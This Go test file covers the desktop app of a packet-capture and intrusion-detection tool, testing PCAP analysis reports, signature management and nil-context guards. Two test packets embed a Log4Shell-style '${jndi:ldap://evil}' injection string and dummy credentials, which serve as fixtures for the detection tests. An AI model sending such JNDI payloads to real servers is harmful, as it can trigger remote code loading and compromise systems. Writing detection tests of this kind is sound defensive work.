package main

import (
	"bytes"
	"context"
	"encoding/binary"
	"net"
	"os"
	"path/filepath"
	"sync"
	"testing"

	"github.com/loudmumble/lamprey/pkg/capture"
)

func buildSyntheticPcap(t *testing.T) string {
	t.Helper()
	var buf bytes.Buffer
	w := capture.NewPcapWriter(&buf)

	eth := make([]byte, 14)
	copy(eth[0:6], []byte{0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff})
	copy(eth[6:12], []byte{0x00, 0x11, 0x22, 0x33, 0x44, 0x55})
	binary.BigEndian.PutUint16(eth[12:14], capture.EthertypeIPv4)

	payload := []byte("GET /?q=${jndi:ldap://evil} HTTP/1.1\r\nHost: example.com\r\nAuthorization: Basic YWRtaW46c2VjcmV0\r\n\r\n")
	ip := make([]byte, 20)
	ip[0] = 0x45
	binary.BigEndian.PutUint16(ip[2:4], uint16(20+20+len(payload)))
	ip[8] = 64
	ip[9] = capture.ProtoTCP
	copy(ip[12:16], net.IPv4(192, 168, 1, 10).To4())
	copy(ip[16:20], net.IPv4(10, 0, 0, 1).To4())

	tcp := make([]byte, 20)
	binary.BigEndian.PutUint16(tcp[0:2], 54321)
	binary.BigEndian.PutUint16(tcp[2:4], 80)
	tcp[12] = 0x50
	tcp[13] = capture.TCPAck | capture.TCPPsh

	pkt := append(append(append(eth, ip...), tcp...), payload...)
	if err := w.WritePacket(1700000000.0, pkt); err != nil {
		t.Fatal(err)
	}

	path := filepath.Join(t.TempDir(), "test.pcap")
	if err := os.WriteFile(path, buf.Bytes(), 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

func TestAnalyzePCAPFullV2Parity(t *testing.T) {
	app := NewApp()
	app.startup(context.Background())

	pcapPath := buildSyntheticPcap(t)
	report, err := app.AnalyzePCAP(pcapPath)
	if err != nil {
		t.Fatalf("AnalyzePCAP failed: %v", err)
	}
	if report == nil {
		t.Fatal("Report is nil")
	}
	if packetCount, ok := report["packet_count"].(int); !ok || packetCount != 1 {
		t.Errorf("expected packet_count=1, got %v (%T)", report["packet_count"], report["packet_count"])
	}
	sections, ok := report["sections"].([]map[string]interface{})
	if !ok {
		t.Fatalf("unexpected sections type: %T", report["sections"])
	}
	titles := map[string]bool{}
	for _, s := range sections {
		if title, ok := s["title"].(string); ok {
			titles[title] = true
		}
	}
	for _, want := range []string{"Credential Detections", "IDS Signature Matches", "HTTP Transactions", "Flows"} {
		if !titles[want] {
			t.Errorf("expected section %q in GUI AnalyzePCAP report, got %v", want, titles)
		}
	}
}

func TestAnalyzePCAPErrors(t *testing.T) {
	app := NewApp()

	if _, err := app.AnalyzePCAP("/nonexistent/file.pcap"); err == nil {
		t.Error("expected error for missing file")
	}
	if _, err := app.AnalyzePCAP(t.TempDir()); err == nil {
		t.Error("expected error for directory path")
	}
	badPcap := filepath.Join(t.TempDir(), "bad.pcap")
	_ = os.WriteFile(badPcap, []byte("not a valid pcap"), 0o600)
	if _, err := app.AnalyzePCAP(badPcap); err == nil {
		t.Error("expected error for invalid PCAP")
	}
}

func TestListInterfacesNonNil(t *testing.T) {
	app := NewApp()
	ifaces, err := app.ListInterfaces()
	if err != nil {
		t.Fatalf("ListInterfaces failed: %v", err)
	}
	if ifaces == nil {
		t.Error("ListInterfaces returned nil slice instead of empty slice")
	}
}

func TestSignatureManagement(t *testing.T) {
	app := NewApp()
	initial := len(app.ListSignatures())
	if initial == 0 {
		t.Fatal("expected built-in default signatures")
	}
	if err := app.AddSignature("", "desc", "pat", "high"); err == nil {
		t.Error("expected error for empty signature name")
	}
	if err := app.AddSignature("CustomRule", "desc", "", "high"); err == nil {
		t.Error("expected error for empty pattern")
	}
	if err := app.AddSignature("CustomRule", "desc", "BAD_TOKEN", "bogus"); err == nil {
		t.Error("expected error for invalid severity")
	}
	if err := app.AddSignature("CustomRule", "test rule", "BAD_TOKEN", "critical"); err != nil {
		t.Fatalf("AddSignature failed: %v", err)
	}
	if err := app.AddSignature("CustomRule", "dup", "OTHER", "low"); err == nil {
		t.Error("expected duplicate signature name to be rejected")
	}
	if len(app.ListSignatures()) != initial+1 {
		t.Errorf("expected %d signatures, got %d", initial+1, len(app.ListSignatures()))
	}
	if !app.RemoveSignature("CustomRule") {
		t.Error("expected RemoveSignature to return true")
	}
	if app.RemoveSignature("CustomRule") {
		t.Error("expected second RemoveSignature to return false")
	}
}

func TestDialogAndExportNilContextGuards(t *testing.T) {
	app := NewApp() // ctx is nil
	if _, err := app.SelectPCAPFile(); err == nil {
		t.Error("expected SelectPCAPFile error when ctx is nil")
	}
	if _, err := app.LoadRulesFile(); err == nil {
		t.Error("expected LoadRulesFile error when ctx is nil")
	}
	if _, err := app.ExportReport("x.pcap", "invalid_fmt"); err == nil {
		t.Error("expected ExportReport error for invalid format")
	}
	if _, err := app.ExportReport("x.pcap", "json"); err == nil {
		t.Error("expected ExportReport error when ctx is nil")
	}
}

func TestProcessLivePacketNilCtxAndConcurrency(t *testing.T) {
	app := NewApp() // ctx is nil — must never panic!
	pkt := &capture.ParsedPacket{
		Timestamp: 1700000001.0,
		IP:        &capture.IPHeader{Version: 4, SrcIP: "10.0.0.1", DstIP: "10.0.0.2", Protocol: capture.ProtoTCP, TTL: 64},
		TCP:       &capture.TCPHeader{SrcPort: 50000, DstPort: 80, DataOffset: 5, Flags: capture.TCPPsh | capture.TCPAck},
		Payload:   []byte("GET /?x=${jndi:ldap://evil} HTTP/1.1\r\npassword=SuperSecret123\r\n"),
	}
	app.processLivePacket(pkt)

	// Concurrent StopSniffing + ListSignatures + AddSignature safety check under -race
	var wg sync.WaitGroup
	for i := 0; i < 4; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			app.StopSniffing()
			_ = app.ListSignatures()
		}()
	}
	wg.Wait()
}
